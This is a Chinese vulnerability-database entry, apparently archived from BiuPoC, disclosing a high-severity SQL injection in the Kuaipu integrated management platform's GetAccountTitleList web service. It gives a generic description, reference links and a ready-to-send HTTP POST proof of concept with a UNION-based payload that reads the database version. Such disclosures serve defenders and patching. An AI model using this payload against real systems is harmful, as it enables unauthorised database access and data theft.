---
title: 快普整合管理平台 GetAccountTitleList SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 快普整合管理平台
published: '2025-08-06 11:13:33'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/c0641ef9-cda8-4ccb-a517-5f13ce75bf80
biupoc_url: https://poc.biu.life/ti/wiXVyosVRGFPFctNjQkmaMW_boDD1He54l2M2-Q2UKMncMD9jnvpwQRKI6t5kyRZHQFhH1CndUXMHl-5Zi23HJWqRCU9OswEPiutkVJSxc5KJFqTHugU
references:
- https://www.ddpoc.com/DVB-2025-9854.html
- https://cn-sec.com/archives/4363299.html
- https://www.ddpoc.com/DVB-2022-3820.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://www.sxxdckj.com/cms/a/xia-men-kuai-pu-xin-xi-ji-shu-you-xian-gong-si-kuai-pu-M8-zheng-he-guan-li-ping-tai-cun-zai-SQL-zhu-ru-lou-dong.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27112
---

# 快普整合管理平台 GetAccountTitleList SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/wiXVyosVRGFPFctNjQkmaMW_boDD1He54l2M2-Q2UKMncMD9jnvpwQRKI6t5kyRZHQFhH1CndUXMHl-5Zi23HJWqRCU9OswEPiutkVJSxc5KJFqTHugU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：快普整合管理平台
- **收录日期**：2025-08-06 11:13:33
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
POST /WebService/wsAutoComplete.asmx/GetAccountTitleList HTTP/1.1
Content-Type: application/x-www-form-urlencoded

prefixText=a'+UNION+ALL+SELECT+@@VERSION,NULL,NULL--&count=1
```

独立文件：[`pocs/2025/2025_快普整合管理平台-getaccounttitlelist-sql注入漏洞.http`](../../pocs/2025/2025_快普整合管理平台-getaccounttitlelist-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/c0641ef9-cda8-4ccb-a517-5f13ce75bf80
- https://www.ddpoc.com/DVB-2025-9854.html
- https://cn-sec.com/archives/4363299.html
- https://www.ddpoc.com/DVB-2022-3820.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-09667
- https://www.sxxdckj.com/cms/a/xia-men-kuai-pu-xin-xi-ji-shu-you-xian-gong-si-kuai-pu-M8-zheng-he-guan-li-ping-tai-cun-zai-SQL-zhu-ru-lou-dong.html
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-27112
